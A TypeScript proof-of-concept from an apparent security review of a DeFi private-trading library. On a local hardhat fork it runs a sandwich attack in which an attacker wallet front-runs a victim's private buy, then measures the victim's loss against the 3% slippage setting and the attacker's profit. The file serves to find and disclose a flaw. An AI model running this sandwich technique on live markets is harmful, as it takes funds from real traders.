/**
 * Review PoC (not part of the suite). minOut is re-derived from live state just before the swap, so a price move that
 * lands before that simulation is not bounded by slippageBps (default 3%).
 *
 *   NODE_USE_ENV_PROXY=1 npx tsx test/.review-trade/sandwich-minout.fork.ts
 */
import { spawn } from "node:child_process";
import { join } from "node:path";
import { createPublicClient, createWalletClient, formatEther, http, parseAbi, parseEther, toHex, type Address, type Hex, type PublicClient } from "viem";
import { generatePrivateKey, privateKeyToAccount } from "viem/accounts";
import { GloamPrivate, elysium } from "@cloakely/sdk";
import { ELYSIUM_MAINNET, ELYSIUM_RPC, privacyUnlockConfig, seatCall } from "../../projects/eloscape/src/index.js";
import { montraTokens } from "../../projects/montra/src/index.js";
import {
  buyPrivately, quote, deployRouter, findMarket, orderFor, recoverPositions, rescueAfterTimeout, rollOver, seatRescue, simulateOrder, swapCall, type TradeSetup,
} from "../../projects/trade/src/index.js";
import { createKeeper } from "../../services/keeper/src/keeper.js";
import { defaultApps } from "../../services/keeper/src/apps.js";

const PORT = 8611;
const RPC = `http://127.0.0.1:${PORT}`;
const ROOT = join(import.meta.dirname, "..", "..");
const K = { alice: generatePrivateKey(), relayer: generatePrivateKey(), seater: generatePrivateKey(), c: generatePrivateKey() };
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
async function rpc(method: string, params: unknown[] = []) {
  const r = await fetch(RPC, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ jsonrpc: "2.0", id: 1, method, params }) }).then((x) => x.json());
  if (r.error) throw new Error(`${method}: ${r.error.message}`);
  return r.result;
}
const node = spawn(join(ROOT, "node_modules", ".bin", "hardhat"), ["--config", join(ROOT, "test", "hardhat.fork.config.ts"), "node", "--port", String(PORT)], {
  cwd: ROOT, stdio: "ignore", env: { ...process.env, FORK_URL: process.env.FORK_URL ?? ELYSIUM_RPC },
});
process.on("exit", () => node.kill());
for (let i = 0; ; i++) {
  try { await rpc("eth_chainId"); break; } catch { if (i > 600) throw new Error("the fork did not start"); await sleep(100); }
}
const chain = { ...elysium, rpcUrls: { default: { http: [RPC] } } };
const T = http(RPC, { timeout: 300_000, retryCount: 3 });
const pub = createPublicClient({ chain, transport: T, pollingInterval: 250 }) as PublicClient;
const W = (k: Hex) => createWalletClient({ chain, account: privateKeyToAccount(k), transport: T });
const alice = W(K.alice), relayer = W(K.relayer), seater = W(K.seater), C = W(K.c);
for (const w of [alice, relayer, seater, C]) await rpc("hardhat_setBalance", [w.account.address, toHex(parseEther("1000"))]);
const ERC20 = parseAbi(["function balanceOf(address) view returns (uint256)"]);
const bal = (t: Address, who: Address) => pub.readContract({ address: t, abi: ERC20, functionName: "balanceOf", args: [who] }) as Promise<bigint>;
const say = (s: string) => console.log("   ·", s);

try {
  const router = await deployRouter(C as never, pub);
  const keeper = createKeeper({ publicClient: pub, relayWallet: relayer as never, seatWallet: seater as never, apps: defaultApps(pub, router), hourlySpendWei: parseEther("50") });
  const submit = (call: { kind: string; to: Address; data: Hex }) => keeper.submit(call, "alice");
  const setup: TradeSetup = { router, keeper: { address: seater.account.address, tip: parseEther("0.0005") } };
  const listed = (await montraTokens({ sort: "volume", limit: 1 }))[0] as { address?: Address; token?: Address };
  const M = await findMarket(pub, (listed.address ?? listed.token)!);
  let saved: unknown[] = [];
  const A = await GloamPrivate.unlock(alice as never, {
    publicClient: pub, chainId: ELYSIUM_MAINNET, ...privacyUnlockConfig(), submit, logChunk: 50_000n,
    records: { load: () => saved as never, save: (x: unknown[]) => (saved = x) },
  } as never);
  await A.shieldHype(alice as never, parseEther("3"));
  const fair = await quote(pub, router, M, "buy", parseEther("1"));
  console.log(`router ${router}, ${M.symbol}; quote the user is shown for 1 HYPE: ${formatEther(fair)}`);
  const atk = C; // any wallet
  const tok0 = await bal(M.token, atk.account.address);
  const h0 = await pub.getBalance({ address: atk.account.address });
  const pub2 = createPublicClient({ chain, transport: T, pollingInterval: 250 }) as PublicClient;
  let fired = false;
  let pending: Promise<unknown> | null = null;
  const origGetBlock = pub.getBlock.bind(pub);
  (pub as { getBlock: unknown }).getBlock = async (...a: unknown[]) => { if (pending) { const p = pending; pending = null; await p; } return (origGetBlock as (...x: unknown[]) => unknown)(...a); };
  const r = await buyPrivately(A as never, setup, M, { amount: parseEther("1") }, (s) => {
    say(s);
    if (fired || !s.startsWith("Buying")) return;
    fired = true; // the seat is funded and visible; the attacker moves the price before the client simulates
    pending = (async () => {
      const o = swapCall(orderFor(M, "buy", parseEther("30"), { deadline: (await pub2.getBlock()).timestamp + 600n }));
      await pub2.waitForTransactionReceipt({ hash: await atk.sendTransaction({ to: router, data: o.data, value: o.value, gas: 3_000_000n } as never) });
    })();
  });
  // onStatus is sync in the lib; give the async front-run time by checking it landed first
  const got = r.got;
  console.log(`   victim got ${formatEther(got)} ${M.symbol} (${((Number(got) / Number(fair)) * 100).toFixed(1)}% of the quote; slippage setting 3%)`);
  const bought = (await bal(M.token, atk.account.address)) - tok0;
  await pub.waitForTransactionReceipt({ hash: await atk.writeContract({ address: M.token, abi: parseAbi(["function approve(address,uint256) returns (bool)"]), functionName: "approve", args: [router, bought] } as never) });
  const s = swapCall(orderFor(M, "sell", bought, { deadline: (await pub.getBlock()).timestamp + 600n }));
  await pub.waitForTransactionReceipt({ hash: await atk.sendTransaction({ to: router, data: s.data, gas: 3_000_000n } as never) });
  const pnl = (await pub.getBalance({ address: atk.account.address })) - h0;
  console.log(`   attacker net (incl. gas): ${formatEther(pnl)} HYPE`);
  console.log(`   RESULT: ${got * 100n < fair * 97n ? "CONFIRMED: the fill is below the user's quote by more than the 3% slippage" : "not reproduced"}`);
} catch (e) {
  console.error(e);
}
node.kill();
process.exit(0);
